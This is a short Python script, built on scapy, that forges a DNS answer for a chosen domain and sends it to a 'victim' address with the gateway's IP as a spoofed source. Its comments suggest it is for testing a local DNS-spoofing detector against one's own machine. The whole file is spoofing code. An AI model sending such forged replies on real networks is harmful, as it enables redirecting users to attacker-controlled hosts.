#!/usr/bin/env python3
from scapy.all import IP, UDP, DNS, DNSQR, DNSRR, send, get_if_hwaddr, Ether
import sys

INTERFACE = "wlan0"
VICTIM_IP = "192.168.18.216"   # Your IP
FAKE_DOMAIN = "example.com"
FAKE_IP = "1.2.3.4"

if len(sys.argv) > 1:
    FAKE_DOMAIN = sys.argv[1]
if len(sys.argv) > 2:
    FAKE_IP = sys.argv[2]

# Build the forged DNS reply
# We'll send it as if it came from the gateway IP (or any DNS server)
src_ip = "192.168.18.1"  # gateway IP (to spoof)
src_port = 53
dst_ip = VICTIM_IP
dst_port = 12345  # random high port, but we need to match the query's source port
                # For simplicity, we'll send a reply that is not tied to a specific query,
                # but the detector may still see it if it looks for the "A" record.

# Build DNS layer
dns = DNS(
    id=12345,
    qr=1,   # response
    aa=1,   # authoritative
    qd=DNSQR(qname=FAKE_DOMAIN, qtype="A"),
    an=DNSRR(rrname=FAKE_DOMAIN, type=1, rdata=FAKE_IP, ttl=300)
)

# Build IP and UDP layers
ip = IP(src=src_ip, dst=dst_ip)
udp = UDP(sport=src_port, dport=dst_port)
packet = ip / udp / dns

# Send on the wire
print(f"[*] Sending forged DNS reply for {FAKE_DOMAIN} -> {FAKE_IP}")
send(packet, iface=INTERFACE, verbose=True)
print("[+] Done.")